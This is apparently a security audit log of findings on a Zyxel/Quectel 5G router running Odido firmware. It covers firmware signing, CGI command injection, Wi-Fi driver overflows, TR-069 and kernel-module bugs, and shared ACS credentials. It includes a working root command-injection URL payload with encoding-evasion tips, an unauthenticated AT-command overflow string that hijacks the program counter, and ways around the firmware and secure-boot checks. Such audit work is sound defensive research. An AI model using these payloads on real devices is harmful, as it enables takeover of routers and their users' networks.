- **F-1903** — The AT route calls sysupgrade directly and bypasses zcmd's Zyxel header/CRC/model/signature checks entirely. Remaining checks: valid gzip tar, contains `vendor_info`, `validate_firmware_image` (fwtool metadata optional, ucert absent, gzip magic). A self-made unsigned dummy archive passed all checks in `sysupgrade -T` test mode (exit 0). With secure boot off (F-1802), unauthenticated persistent firmware replacement from the LAN is therefore highly likely; the actual flash was deliberately not performed. — confirmed (checks) / likely (end-to-end)
- **F-1904** — atcid DoS: after a client connection closed (seen after a QFOTADL session) atcid spun in a busy loop reading the closed socket (EOF, ~6,600 reads/s) and stopped accepting connections until restarted. Restored with `/etc/init.d/atcid restart`. — confirmed (live, strace)

## Round 8 — older firmware images (2026-12-04) [23-version-history]
- **F-2601** — Four Odido images (b7D0528, b9D0806, b11D0326, b17D0430) from tikketak's share (`firmware_images/`, SHA256SUMS.txt) all pass `openssl dgst -sha512 -verify` with the device's own `/etc/pubKey.pem` → genuine Zyxel-signed images. — confirmed
- **F-2602** — All four decrypted with only the public key from the rootfs (`artifacts/fw_diff/decrypt.py`), confirming F-603 in practice. Payload = gzip tar with vendor_info and full partition set (preloader, lk, tee, boot, root.squashfs, modem, dsp, MCF, …). — confirmed
- **F-2603** — b17D0430 image's root.squashfs and boot image are byte-identical to the owner's device (rootfs_b, boot_b). — confirmed
- **F-2604** — File-level history: b7→b9 removed A-GPS/SUPL stack and Quectel RIL service (62 files); b9→b11 added DDNS (`ez-ipupdate`, the F-033 entry point) and removed Zyxel `app-agent`; b11→b17 moved OpenSSL 1.1→3, added `ql_set_modem`. Quectel SDK: P11 (b7, Dec 2023) → P14 (b9/b11, Mar 2024) → MD800 P31 (b17, Aug 2024). — confirmed (`artifacts/fw_diff/file_diff_summary.txt`, vendor_info)

## Round 8 — web uploads and file handlers, static (2026-12-04) [20-web-uploads]
- **F-2201** — **`/cgi-bin/ZYEEACT?action=NEW?name=…` (any session, GET) → esmd (root) → `zyeecmd new <name>` → `system("cp … /misc/modsw/tr157du/zyee/<name>/lxc.conf /var/lib/lxc/<name>/config")`: shell substitution in the 32-byte name runs as root.** — likely (code chain)
- **F-2202** — `ZYEEACT` `DEL` with a `../` name → `rm -rf /misc/modsw/tr157du/zyee/<name>`: deletes any existing directory as root (e.g. `/data/xdata`). — likely
- **F-2203** — libclinkc parses multipart and writes file parts to `/tmp` before authentication, no size cap, single-threaded server loop → unauthenticated LAN DoS. — likely
- **F-2204** — `/cgi-bin/Firmware_Upgrade` is open to every account (no level check); header checks then `zcmdReqFirmwareUpgrade`, signature optional (F-602). — confirmed (code)
- **F-2205** — Online firmware upgrade downloads with `CURLOPT_SSL_VERIFYPEER=0` and unzips into `/tmp` (BusyBox 1.33.2 strips `../`). — confirmed (code)
- **F-2206** — Config restore for admin: page whitelist with whole-subtree copy (IP, Routing, Cellular, RemoteManagement…) → F-1805/F-1806 payloads restorable; ManagementServer/supervisor group not; integrity only the per-device AES key. — likely
- **F-2207** — `ROMD?action=save` (any session) copies the live config to `/xnvfile/romd`, which is loaded after a factory reset → injected values survive reset. — likely
- **F-2208** — Certificate import: no injection or traversal (fixed paths, execlp, `'` rejected); `pass:'…'` quoting breaks password-protected imports; `&priv=` stack overflow bounded by the 1 KiB request line (no impact); filename stored unfiltered (XSS guess). — confirmed / guess
- **F-2209** — Multipart parser: NUL at unclamped index, `name=`+6 and CSRFToken 0x41 over-reads; contained, no control flow. — confirmed (code)
- **F-2210** — DECT/Phonebook uploads parked in `/var`; Wwan_Upgrade stub; MultiLangSave writes no file; client file names never reach a shell. — confirmed (code)

## Round 8 — Wi-Fi driver, TR-069 parsers, EasyMesh rest, kernel modules (2026-12-04) [18, 19, 21, 22]
### Wi-Fi driver mt_wifi.ko [18-wifi-driver]
- **F-2001** — **Kernel heap overflow from any beacon in radio range**: Multi-Link element per-STA profile defragmentation (`parse_multi_link_ie` 0x2cf320 → `defrag_multi_link_per_sta_profile` 0x2ceb98) copies up to ~1,170 bytes into a 576-byte buffer because the size check reads the wrong byte; ~150 attacker bytes past the object; parsed even in Wi-Fi 6 mode. — confirmed (code) / likely (reachability)
- **F-2002** — Second unbounded copy in the same chain (`parse_multi_link_per_sta_profile` 0x2cee10). — confirmed / likely low
- **F-2003** — **One zero byte written at a chosen stack offset by an 802.11k Neighbor Report Request** (`RRM_PeerNeighborReqAction` 0x388520, `buf33[ssid_len]=0`); attacker associates (open auth, no PSK), RRM enabled here; can skip the canary → likely remote kernel crash. — confirmed (code) / likely (crash)
- **F-2004** — Association request RSN/WPA/OSEN/RSNXE copied at len+2 into 255-byte fields (2-byte overflow inside struct). — likely, low
- **F-2005** — GAS query over-read up to 64 KiB (Hotspot/DPP only, likely off). — confirmed code / likely unreachable
- **F-2006** — Probe request, FT, MBO/OCE, MSCS, HE/EHT, auth/SAE, EAPOL M2 parsers sound (old public WPS IE bug fixed). — confirmed
- **F-2007** — `iwpriv` private ioctls: no in-module capability check; SET needs CAP_NET_ADMIN via the WEXT core, GET/SHOW open to local users; 136 strcpy/sprintf sites not individually reviewed. — likely
- **F-2008** — Stack protector in 697 functions, hardened usercopy; FORTIFY likely off. — confirmed/likely

### TR-069 remaining parsers [19-tr069-parsers]
- **F-2101** — Stack overflow (no canary in ztr69) via SetParameterValues on `*.Interface`/`*.LowerLayers` names under TR-181 (strcpy into 1031 bytes); this unit uses TR-098 but the ACS can likely switch the model. — confirmed code / likely reachable
- **F-2102/F-2103** — Two heap overflows in libclinkc Digest response generation (nonce strcpy, algorithm/opaque strcat) triggered by the ACS's first 401. — confirmed
- **F-2104** — Connection-request listener copies the client's Digest nonce into a heap block before auth (pre-auth heap overflow, management network only; secret path revealed in Informs). — confirmed code / likely reachable
- **F-2105** — WWW-Authenticate parser writes past a 32-entry pointer array. — confirmed bug / likely crash
- **F-2106** — Multiple NULL-dereference crashes on malformed ACS answers; unlimited redirects; no XML depth limit. — confirmed/likely
- **F-2107** — **ztr69 sends the ACS username/password to a fake ACS that asks for Basic auth, and forwards them on redirects (even to http)**. — confirmed
- **F-2108** — Root command injection via TR-098 `LANDevice.i.Hosts.Host.i.X_ZYXEL_EXT.L2DevCtrl_FWURL` (only parentheses escaped) — needs a OneConnect extender on the LAN. — confirmed code / likely reachable
- **F-2109** — expat without external entities (no XXE); other RPC parsers bounded. — confirmed
- **F-2110** — NextLevel ignored, AccessList never parsed, read-only enforced only by zcfg; Wi-Fi PSK readable by ACS when a feature bit is set. — confirmed/guess
- **F-2111** — Every Inform sends IMSI (in URL), serial, versions, ProvisioningCode, ConnectionRequestURL with secret path, WAN IP; ACS can read anything else on demand. — confirmed

### EasyMesh remainder [21-mapd-1905] (all require EasyMesh enabled; off on this unit)
- **F-2301** — mapd receives raw TLVs from p1905_managerd over a Unix socket and re-parses them. — confirmed
- **F-2302** — mapd HE-capabilities TLV: up to 255 bytes into a 48-byte stack buffer (canary → crash). — likely
- **F-2303** — mapd R3 Device Inventory TLV: heap overflow (~0x96 bytes past a 0x478-byte object). — likely
- **F-2304** — p1905_managerd DPP chirp TLV in AP-Autoconfig Search: 255 bytes into 32-byte field before role check (canary → crash). — confirmed code / likely crash
- **F-2305** — mapd MBO non-preferred-channel parsing overflows a client entry; reachable via 1905 messages and possibly via a Wi-Fi association request before the handshake. — likely / guess (over the air)
- **F-2306/F-2307** — Other p1905_managerd copies bounded; latent mapd SSID bug shielded. — confirmed/likely
- **F-2308** — No network-fed system()/popen in mapd/bs20/zyMAPSteer. — confirmed
- **F-2309** — Default (EasyMesh off): none reachable; enabled: LAN (and maybe pre-handshake Wi-Fi). — confirmed/likely/guess

### Vendor kernel modules [22-kernel-modules]
- **F-2401** — mapfilter netlink (proto 26) has no capability check: any local user can install DNS drop lists, DSCP/VLAN rewrite rules, change uplinks (traffic tampering/DoS). Loaded even with EasyMesh off. — confirmed code / likely impact
- **F-2402** — mapfilter netlink handlers trust in-message counts → kernel out-of-bounds read, possible oops. — confirmed
- **F-2403** — mapfilter setsockopt sets the 1905 AL MAC without capability check. — confirmed, low
- **F-2404** — **hw_nat DS-Lite parser reads the inner IPv4 header 800 bytes past the IPv6 header** (`add x21,x21,#0x320`), triggered by routed IPv6 packets with next-header 4 → bad NAT entries or crash (panic=3 → reboot). — confirmed code / guess impact
- **F-2405** — conninfra conndump genetlink family lacks GENL_ADMIN_PERM (any user receives firmware coredumps). — confirmed/likely
- **F-2406** — World-readable debug files (`/proc/driver/conninfra_dbg` 0664, hw_nat `gre_ipaddr` 0x644 typo). — confirmed, low
- **F-2407** — usb_net RNDIS trusts host offsets (only reachable in USB device mode). — confirmed code / likely unreachable
- **F-2408** — No non-root → root path via vendor char devices or /proc writes. — confirmed
- **F-2409** — Mitigations: stack canaries, hardened usercopy, PAN; no kptr_restrict/dmesg_restrict; panic=3; suid_dumpable=2 with cores in /tmp. — confirmed/likely

### Version history b7 → b9 → b11 → b17 [23-version-history]
- **F-2501** — Releases 2024-05-28 (b7), 2024-08-06 (b9), 2025-03-26 (b11), 2025-04-30 (b17); modem fw P18 → P31 → P31 → P47; OpenSSL 1.1 → 3 in b17; TEE a debug "-dirty" build in all. — confirmed
- **F-2502** — b11 preloader drops its USB download path (DA download, Quectel GPIO79 force-download); BootROM and UART META remain. — confirmed (strings)
- **F-2503** — All four images use the same root and image signing keys; all cert version fields 0; preloader FILE_INFO version 1. — confirmed
- **F-2504** — **Downgrade to b7/b9 would very likely be accepted** (same key, versions 0, no Linux check, secure boot off); risks are modem/NVRAM and config compatibility, and the ACS re-pushing b17. Answers Q-010. — likely (not tested)
- **F-2505** — **b7 still listed B8/B20/B28 and n8/n20/n28; removed in b9** and not restored; no other band list exists. — confirmed
- **F-2506** — The shared ACS login was added to `rom_convert` in b11 (not in b7/b9). — confirmed
- **F-2507** — b7→b9 Odido config changes (STUN route → ETH_SPD + SP trust domain, second Ethernet WAN off, IPPT mode, admin pages trimmed, password rule); TR-069 settings unchanged in all four (CheckCertificate false). — confirmed
- **F-2508** — The DDNS injection sink already exists in b9 (likely b7); b11 only added ez-ipupdate and exposed the DNS page to admin. — confirmed (b9)
- **F-2509** — b9 DAL had no privilege check at all; b11 added `denyHandlerMedium` and server-side login level (the forum's "lockdown"), but left the catch-all (F-701) and ddns open. — confirmed
- **F-2510** — The unauthenticated zhttpd crash and the RDM_OID catch-all exist since b7. — confirmed/likely
- **F-2511** — Fixes: b9 removed a bundled 2013 Zyxel test certificate with private key and added cookie/domain validation in libztr69; b11 added Secure cookie flag, length checks, LAN reject rules. — confirmed/likely
- **F-2512** — Unchanged in all versions: AT port 17171 with QFOTADL/QFOTAUPG, TR-069 script download (`/tmp/altiboxscript` → `/tmp/script_downloaded` in b11), 0777 zcfg sockets; b17 added more unauthenticated AT handlers (QADBCTL, QSECBOOT, QKENDC, ERAT). — confirmed
- **F-2513** — `app-agent` (removed b11) was a LAN-only One Connect app agent, off by default, no phone-home. — confirmed/likely

## Round 9 — ZyEE verification (2026-12-04) [10-verification, 20-web-uploads]
- **F-2701** — **Verified: any `admin` session gets root command execution with one GET.** `/cgi-bin/ZYEEACT?action=NEW?name=$(touch$IFS$1zyR9)` (level medium) → esmd (root) ran `zyeecmd new <name>` → `cp -av …` via system() → `/zyR9` created owned by root. The handler takes the name raw from the URI (no URL decoding), so the payload must avoid characters the browser encodes (`{}` space `/`); `$IFS$1` works as separator. A plain name (`probe1`) creates a real container as root. — confirmed (live)
- **F-2702** — Cleanup hazard confirms F-2202: every delete path (`ZYEEACT DEL`, zcfg Action=Delete, `zyeecmd del`) runs `rm -rf /misc/modsw/tr157du/zyee/<name>` through the shell, so a name containing a command substitution expands to the zyee root directory and would delete all containers. — confirmed (code), deliberately not executed

## Round 10 — further verification (2026-12-04) [10-verification]
- **F-2801** — Verified: the unauthenticated UPnP device description (`http://192.168.1.1:38400/description.xml`) contains the device's real serial number (hash-compared with Device.DeviceInfo.SerialNumber). Confirms F-1312. — confirmed (live)
- **F-2802** — Verified CallStranger class (F-1306): SUBSCRIBE without auth accepted with CALLBACK to an arbitrary LAN address and to an internet address (192.0.2.1, TEST-NET); zupnp immediately opened TCP connections to both, the latter via the WAN with the public IP. A LAN device can make the router send HTTP requests to arbitrary internet hosts. Subscriptions expire after 60 s; UNSUBSCRIBE returned 412. — confirmed (live, conntrack)
- **F-2803** — Verified F-2203: during an unauthenticated multipart POST, zhttpd wrote the uploaded part to `/tmp/file_XXXXXX` (root, RAM) before answering 401, then deleted it. Large/slow uploads → memory exhaustion (not tested). — confirmed (live)
- **F-2804** — **Verified F-1604: an unprivileged user (uid 65534 `nobody`) can read and change any configuration through zcmd** (`ztr69cli set` succeeded; value confirmed as root, restored). With F-1805/F-1806 this is local privilege escalation to root for any process on the device. — confirmed (live)
- **F-2805** — A single HTTP POST to TCP 17171 (as a browser would send) returns nothing (AT body not executed) but **hangs atcid** in its closed-socket busy loop (~9,500 reads/s, no new connections) until restarted — unauthenticated DoS of the AT service, also triggerable by a web page if the browser allows the request. — confirmed (live)
- **F-2806** — **Verified F-1206 as pre-authentication control-flow hijack**: `AT+QXQCN=0<120×'A'>,1` (no login, LAN) overflows the 64-byte buffer in `quectel_at_qxqcn_hdlr`; atcid (root) crashed with **PC = 0x41414141414141, LR/FP = 0x4141414141414141** (core dump) — the program counter of a root process is attacker-controlled. atcid is non-PIE and libql_atcmd has no canary. Payload chosen so the truncated command contained no sysfs redirect (TX power unchanged). procd respawned atcid. No exploit was built. — confirmed (live)
- **F-2807** — Verified F-2204: an `admin` session (level medium) can POST to `/cgi-bin/Firmware_Upgrade`; a 47-byte non-image was processed and rejected on content (`ZCFG_INVALID_IMAGE`), not on privilege. The rejected upload stayed in `/tmp/file_*` (not cleaned up). Nothing flashed. — confirmed (live)
- **F-2808** — Verified F-2207: an `admin` session's `POST /cgi-bin/ROMD?action=save` wrote `/xnvfile/romd` (173,781 bytes, a plain copy of the live config) to the partition a factory reset keeps; values injected via F-1805/F-1806 would therefore survive a factory reset. Removed with `action=clean`. — confirmed (live)

## Round 11 — open questions (2026-12-04)
- **F-3401** — Q-006/Q-011 live: IMS not registered (`AT+CIREG?` → 2,0,0), so IMS-off (F-045) is effective. 5G SA: modem RAT 19 (4G/5G), SA band mask set (n1,n3,n5,n7,n38,n40,n41,n75,n77,n78), `SupportedAccessTechnologies` includes NR5G-SA, preference Auto, yet `+C5GREG: 0,0` → no SA registration; the limitation is network/SIM-side (SA not offered to this subscription/APN or not available), not the modem. — confirmed (modem) / likely (network cause)
- **F-3402** — Q-009 live: driver profiles WirelessMode 16/17 (Wi-Fi 6), 4×4 TX/RX streams, 5 GHz running on ch 40 at 160 MHz (auto channel moved from 52), MldGroup 0, RRMEnable=1, PMF capable but not required (MFPC=1, MFPR=0 → non-PMF clients allowed, relevant to F-2003); an AP-client interface `apclii0` exists. Physical antenna count not checked (needs opening the case). — confirmed (live)
- **F-3403** — Q-004 live: `X_ZYXEL_GUI_CUSTOMIZATION.Flag1` = 0x1118F423 at runtime, exactly as derived in F-305; the admin MenuList (37 entries) omits Firmware Upgrade, TR-069, SNMP, ZyEE, Time, static Routing, Certificates (F-310 confirmed) — while those functions remain reachable through the API (F-701, F-2201, F-2807). — confirmed (live)

## Round 11 — /data forensics leftovers (2026-12-04, page 02 §8)
- **F-3201** — AEE `.dbg` = ZIP with an XOR-ed first header and central directory, ZipCrypto members (firmware-wide password `ae_db_xx_secret` in `libaed.so`, byte-adjusted in `zipOpenNewFileInZip3_64`), scrambled names. 50/51 members decoded. — confirmed
- **F-3202** — 12 Jan 2026 KE: write to LIST_POISON1+8 in `vchan_tx_submit`, reached from `serial8250_tx_dma` in the UART-DMA completion softirq (`mtk_uart_apdma`). It interrupted `ifconfig` reading `/proc/net/dev`, which only gave the context. Preceded by days of `skip free for NULL PTR` / `flush TX -110` every ~60 s. Driver race bug, not hardware, not user-triggered. DoS only; no remote path seen. — confirmed (cause), likely (not remotely triggerable)
- **F-3203** — KE uptime 55.2 days, so no reboot between 18 Nov 2025 ≈19:28 and 12 Jan 2026. The 3 Dec 2025 event was a 6-minute APN outage. — confirmed
- **F-3204** — MRD 0x7200 = `_encrypt_` (zcmd static key) EC P-256 private key matching the 0x5200 Zyxel-Cloud device certificate. It is the unit's cloud identity, and there is no reader in the b17 firmware. Recoverable by anyone holding `.xmrd`. — confirmed
- **F-3205** — The running kernel on 12 Jan 2026 was the b17 kernel (`Tue Nov 19 06:26:17 2024`, Quectel V1.12) with modem P47. This revises F-206: b17's kernel was in use by 18 Nov 2025; the 10 Feb 2026 multiboot was a re-flash. — confirmed (kernel), likely (re-flash)
- **F-3206** — The 11 Apr 2025 upgrade (b9/P31 → P47) came via sysupgrade (TR-069/GUI), not FOTA. Its image is most likely an unreleased ACJG.1 pre-b17 build (P47 exists only in b17, which is dated 30 Apr). b17D0430 followed at the 18 Nov 2025 reboot or on 10 Feb 2026. — likely / guess (which of the two)
- **F-3207** — The AEE DB in `/data/log/aee_exp` holds copies of modem NVRAM (nvdata, protect_s/f), survives a factory reset, and its password is firmware-wide. "7 May 2024" (`reboot_info`) is b9's build epoch, not a real date. — confirmed / likely

## Round 11 — meta_tst, DNS logging, Wi-Fi 7 plan (2026-12-04, page 25)
- **F-3301** — Q-017: the meta_tst "calibration" trigger is not reachable via atcid (TCP 17171) or atci_service. atcid replies only on the socket of the device that sent the current line (`FUN_00406338`, set at 0x408530); meta_tst sends nothing in normal mode; the string occurs in none of atcid, atci_service or libql_atcmd. — confirmed
- **F-3302** — `AT+QBOOTMODE="download"` (0x10ca94) reboots into flash-download mode, not META: an unauthenticated LAN reboot (DoS), not a way into factory mode. META boot is chosen only by the preloader. — confirmed
- **F-3303** — `AT+EMETACFG` can probably be passed to the modem through atcid; it would switch the modem's mode and likely cut cellular data, but does not start meta_tst. Not tested by design. — guess
- **F-3304** — Factory mode is MediaTek META (NVRAM/IMEI, proinfo, RF calibration) over USB or a TCP listener; the mode is RAM-only, but NVRAM writes made in it are permanent. — likely
- **F-3305** — DNS query logging comes from `-q` hard-coded in `/etc/init.d/dnsmasq.sh`, not from zcfg (zcfg only sets the DHCP/RA log flags). Queries go to `/var/log/all.log`; `logbackup.sh` copies it to `/xlog` hourly at :50. — confirmed
- **F-3306** — Changing FOTA settings runs `crond.sh restart`, which rebuilds `/etc/crontab` from `/etc/crontab.x/*`; disabling a job needs the fragment removed, not just the crontab line. — confirmed
- **F-3307** — `pwrmonitor.txt` is written every 5 min by `/sbin/rt6056_test.sh`; `pwrmonitor_guishow` only reads the last 576 lines (corrects page 02). — confirmed
- **F-3308** — Zyxel's Wi-Fi reload already knows 11be (`iwpriv set phymode 23/22`, then checks `iwconfig` for "IEEE 802.11be"); only the .dat generator and zywifid's parser leave it out. — confirmed
- **F-3309** — zywifid rewrites whole .dat files and reloads each band via hostapd (remove, down, add). On MediaTek, MLO is `MldGroup`/`EHT_ApEmlsr_mr` in the .dat; hostapd needs only `ieee80211be=1`. — confirmed in code, effect untested
- **F-3310** — The owner's laptop card is a Killer AX1675x (Wi-Fi 6E, no 802.11be): Wi-Fi 7 gives it no gain. — confirmed (Windows driver report)
- **F-3311** — 160 MHz on 5 GHz needs DFS channels 52–64, so each Wi-Fi reload costs a 60 s radar check; with 2.4 GHz off, clients lose Wi-Fi for ~1–1.5 min. — likely
- **F-3312** — The old `/xlog` history (hourly archives, NVLOG, power log) can be deleted without side effects; files are recreated. Zeroing first is best effort on eMMC. — likely
- **F-3404** — Internet side, live: no global IPv6 address on any interface (IPv4 only; NB the IPv4 address is public, not CGNAT — see F-3601), so the "IPv6 firewall off" GUI setting (page 03) exposes nothing today. ip6tables INPUT still ends in `! -i br+ -j DROP` (only NDP/RA ICMPv6 and established traffic accepted from WAN); FORWARD policy ACCEPT but nothing routable. Services listen on :: (80, 443, 20443, 22, 53, 547), so if Odido ever enables IPv6, re-check FORWARD and INPUT. — confirmed (live, read-only)

## Round 11 — signing keys and boot-chain enforcement (2026-12-04, page 01 §9)
- **F-3101** — The boot0 trailer (0x5d858–0x60b94) is the stale tail of the longer b9D0806 preloader (matches b9 0x5d058–0x60394 exactly); b17's shorter preloader was written over it without erase, so b9 was installed on this unit before b11/b17. — confirmed
- **F-3102** — The root key (`0d341acf0703…`) and image key (`e4c6bfdbe196…`) match none of ~45 public 2048-bit MediaTek/mtkclient/reference-tree keys (incl. MediaTek default test keys); no GitHub/web hits. Most likely a Quectel or Zyxel project key. — confirmed (comparison)
- **F-3103** — Software secure boot is enabled at build time: the preloader security config and lk both carry 0x11 ("enable"), which lk treats as "verify" regardless of eFuse. — confirmed (values, lk code) / likely (preloader code)
- **F-3104** — lk's per-partition policy is MediaTek's unchanged reference table; seccfg is empty, so lk treats the device as locked and verifies every image it loads. — confirmed (code) / likely (runtime)
- **F-3105** — With the eFuse off, lk checks each image's root key against its own built-in copy, then the cert chain and hashes; any failure panics, so the image does not boot. — confirmed
- **F-3106** — The dm-verity table in the signed boot image has no error-tolerant options, so a modified rootfs block reads as an I/O error; changing rootfs without boot fails. — confirmed (table) / likely (runtime)
- **F-3107** — The BootROM does not verify the preloader (eFuse secure boot off, F-1802), so the preloader is the real root of trust: a patched preloader + lk (one byte each, 0x11→0x00, preloader file offset 0x3e8, or swapped keys) would give full persistent control. Without that, only official signed images (incl. downgrades, F-2504) and unverified data partitions can be changed — which F-1903 already allows pre-auth. — likely, untested (bricking risk)
- **F-3108** — pi_img = MediaTek "PICACHU" CPU voltage-calibration data for mcupm; dpm = DRAM power-manager firmware (three parts) loaded by lk. — likely
- **F-3109** — Writing an "unlocked" seccfg would also disable lk verification without touching the preloader; it probably needs a checksum encrypted with the chip's hardware key, not producible from Linux directly. — guess

## Round 11 — wapp review (2026-12-04, page 24)
- **F-2901** — wapp starts as `wapp -d1 -v2 -iNL80211` without interface args (start script needs the missing `/sbin/l1dat`): MBO/OCE, ANQP/HS2.0, BTM/ANQP events and its own RRM/WNM enable are skipped; EasyMesh glue off (`MapMode=0`); DPP TCP 7871 listener not started. No TCP/UDP listener (matches F-905). — confirmed (code/config); live process state not checked
- **F-2902** — No IAPP code anywhere in the rootfs: the CVE-2024-20017 path is absent although wapp's source (8 Nov 2023) predates the fix. — confirmed (absence)
- **F-2903** — New root shell sink on the WPS backhaul-credential path (cf. F-1407): `0x484b08` → `0x482fac` runs `system("sed -i 's/KEY.*/KEY=<SSID or PSK>/g' /data/map_cfg_agent_bh_profile.txt")`; a single quote in the received SSID/passphrase breaks out; runs before the checks that gate F-1407; file is persistent. Needs the agent backhaul-WPS flag (`wapp+0x11cd0`, EasyMesh WPS-PBC). — sink confirmed; reachability guess
- **F-2904** — MSCS QoS action frames from an associated client reach wapp ungated; `0x496114` copies a descriptor by its own length byte without checking frame length (heap over-read up to ~250 B into a fixed global, sent only to mapd); `0x496b8c` lacks a minimum-length check. No OOB write. — likely, low
- **F-2905** — Other over-the-air-fed parsers bounded (probe req ≤200, assoc req ≤0x400, beacon report ≤0x400, neighbor list ≤128) but trust driver-set lengths (`genl_event_handler` @0x418fdc passes no attribute length). DPP (gated by `DppEnable`) and CoSR (per-BSS flag) not fully audited. — confirmed / likely
- **F-2906** — wapp never sends RRM command 8 and has no Neighbor Report Request event: 802.11k NR requests stay in the driver (Q-024; F-2003 reachability unchanged). — confirmed (wapp) / likely (overall; hostapd binary not disassembled, runtime configs lack `rrm_neighbor_report`)
- **F-2907** — Control plane local only (`/tmp/wapp_ctrl`, `/tmp/wapp_server`, netlink). Non-PIE, full RELRO, NX, canaries, no FORTIFY; started outside procd, so not restarted after a crash. — confirmed / likely

## Round 11 — Wi-Fi driver reachability (2026-12-04, page 18 §7)
- **F-3001** — The two flags gating the idle beacon handler are the ATE (factory test-mode) checks: `ad+0x136a7cc` bit 0, and `ad+0x136b8f8==1` with `[ad+0x136b900]+0x848` bit 0. Both off in normal AP use; no init script starts ATE. (Old wiki offsets were 0x8000 too low; fixed.) — confirmed code / likely runtime
- **F-3002** — In AP mode every received beacon goes `ap_dev_rx_mgmt_frm` → sync state machine (msg 6) → `PeerBeaconAndProbeRspSanity`; no associated client needed, client-mode checks skipped for AP interfaces. — confirmed
- **F-3003** — The driver never sets the hardware filter that drops foreign beacons (`MtfAsicSetRxFilter` never called); firmware default decides, probably pass-through (BSS colour/OBSS/SR logic needs them). — confirmed driver / likely firmware
- **F-3004** — Multi-Link element parsing depends only on frame content (`ie_list+0x110` bit 14, 0x16b38c); `WirelessMode` 16/17 and `MldGroup=0` are never checked, so F-2001 does not need Wi-Fi 7 enabled. — confirmed
- **F-3005** — Further paths to the same parser: boot-time ACS on both bands (`AutoChannelSelect=3`, `ACSCheckTime=0`), 2.4 GHz 20/40 coexistence scan (`HT_BSSCoexistence=1`), unused AP-client join (`ApCliEnable=0`). `RRM_BeaconReportHandler` also calls it but bodies ≤224 B cannot overflow the 576 B buffer. — confirmed
- **F-3006** — The NR-request hand-off flag (`ad+0x14e7d2`) is set only by RRM command 8 (OID 0x94c), which no shipped binary sends; `RRM_PeerNeighborReqAction` handles every request (F-2003 path live). — confirmed / likely
- **Q-023 verdict:** F-2001 likely reachable over the air, pre-auth, zero-click, from any transmitter in range; only the firmware RX filter is unconfirmed, and boot-time scans are a second path. **Q-024 verdict:** F-2003 likely reachable by a non-PMF client after open association (before the WPA2 handshake); whether action frames are accepted pre-handshake is unconfirmed.
- **F-3007** — Live read-only check (2026-12-04): runtime b0/b1 profiles have `AutoChannelSelect=0` (not 3), so the boot-time ACS path of F-3005 is not active in the driver profile (channel choice is done elsewhere); `HT_BSSCoexistence=1`, `RRMEnable=1`, `PMFMFPC=1`/`PMFMFPR=0`, `ApCliEnable=0`, `WirelessMode` 16/17 as expected. No `ated` and **no `wapp` process running** (only hostapd), so F-2903/F-2904 are not reachable on this unit as it runs now (consistent with F-2907: not supervised). `iwpriv <if> get_site_survey` returns errno -95 (not supported), so the firmware beacon-filter question (F-3003) cannot be settled read-only; it needs an over-the-air test (Q-027b). — confirmed (live)

## Round 12 — what the shared ACS credentials enable (2026-12-04, page 15 §12, page 26)
- **F-3501** — CPE→ACS authentication has no per-device secret: shared username/password (identical in
  `rom_convert`, b11/b17 defaults and the live config), no client certificate (`CertificateNumberOfEntries=0`), the
  ACS cookie is ACS-issued and optional. Identity = claimed OUI/ProductClass/serial + `rid=<IMSI>`. — confirmed (CPE);
  ACS-side IMSI/address binding unknown.
- **F-3502** — Serial structure: letter + YY + digit + letter + WW + 6-digit sequence (year/week per
  `checkSerialNumberMatch`); IMSI = MCC + Odido MNC + 10-digit MSIN. Both enumerable and sent in every Inform. —
  confirmed (format) / likely (guessability).
- **F-3503** — Connection-request username/password (12 + 12 mixed-case alphanumerics) were set by the ACS (empty in
  all four firmware defaults, not in `rom_convert`) and are not derived from serial, IMSI, MAC or their hashes; most
  likely random per device. — confirmed (tests) / likely (per device).
- **F-3504** — The ConnectionRequestURL path is `MD5(interface IP)` in uppercase hex, truncated to 30 characters
  (`FUN_00188668` @0x188668, libzcfg_be); verified on this unit and 10 log entries. It is not a secret. — confirmed.
- **F-3505** — The connection-request listener binds `"::"` with SO_BINDTODEVICE to the management interface
  (`cg_socket_bind_MARK` @0x11e8e8); with an empty `ActiveBoundInterface` it would listen on all interfaces with no
  `INPUT_CWMP` rules. — confirmed.
- **F-3506** — `INPUT_CWMP` accepts TCP 7547 from any source on the management APN; the trust-domain feature only ever
  adds `-s` to the UDP rule, never to TCP (`insertRuleCwmp` @0x1b9588); trust domains are empty here. Counters were 0
  in the 29 Nov dump (no connection requests used). — confirmed.
- **F-3507** — F-2104 (pre-auth nonce copy) is reachable by anyone who can route TCP to a modem's management address:
  path computable (F-3504), no source filter (F-3506). Needs CWMP on (default). Whether subscribers can reach each
  other on the management APN is Odido-side. — confirmed (modem side) / guess (network).
- **F-3508** — Management APN: a /29 in 100.64.0.0/10 (stable over 5 days), routes to a public /29 (ACS) and a /29 in
  10/8 (SP host), no policy routing; DNS for `acs.indetel.net` goes to two public per-domain resolvers outside those
  routes, i.e. over the internet APN. Inbound on the management APN: only TCP 7547 (any source), UDP 7678 (any, no
  listener), UDP 68, TCP 443 from the SP trust nets, established. — confirmed (routes, rules) / likely (DNS path).
- **F-3509** — GetParameterValues blanks attr-0x1000 parameters (ACS/CR/STUN/PPP/DDNS/SMTP/account passwords, Wi-Fi
  PSK/passphrase/WEP); Wi-Fi keys would be shown only with `X_ZYXEL_Feature` bit 2 (this unit: 1, so hidden). Not
  blanked: APN password, WPS AP PIN, certificate private keys, SIM PIN, SENSE keys, tunnel key, all usernames.
  Masking is moot against a hostile ACS (config Upload, F-1507). — confirmed (attrs, code) / likely (handler values).
- **F-3510** — The ACS login is not reused for Download/Upload servers, FOTA, LifeMote, XMPP, STUN or the web GUI; it
  only leaks through Basic downgrade and redirects (F-2107). — confirmed.
- **F-3511** — Format-string bug: `insertRuleCwmp` passes `X_ZYXEL_V4TrustDomain`/`V6TrustDomain` (and each comma
  token) to `snprintf` as the format, in root `zcmd`; writable by the ACS (TR-098 SPV) and by LAN admin (F-908). —
  confirmed (bug) / likely (memory write with `%n` on musl).
- **F-3512** — Retained TR-069 traffic (29 Nov – 4 Dec) is Inform + one GPV per session only; the CPE replays the
  ACS's `AX_MONITOR_COOKIE` in the next session (one value seen in 23 sessions). — confirmed.
- **F-3601** — Live (read-only, 4 Dec): the internet APN (`ccmni1`) holds a **public IPv4 address** (/29), not CGNAT. Inbound WAN traffic is stopped only by `INPUT ! -i br+ -j DROP` (≈3,000 unsolicited packets dropped since boot). Remote management is LAN_ONLY for HTTP/HTTPS/SSH/PING, FTP/Telnet off; TR-069 and the management APN are off on this unit (owner change, BASELINE). A single remote-management or ACS change would expose zhttpd (pre-auth crash F-902) to the internet. Corrects F-3404. — confirmed (live)
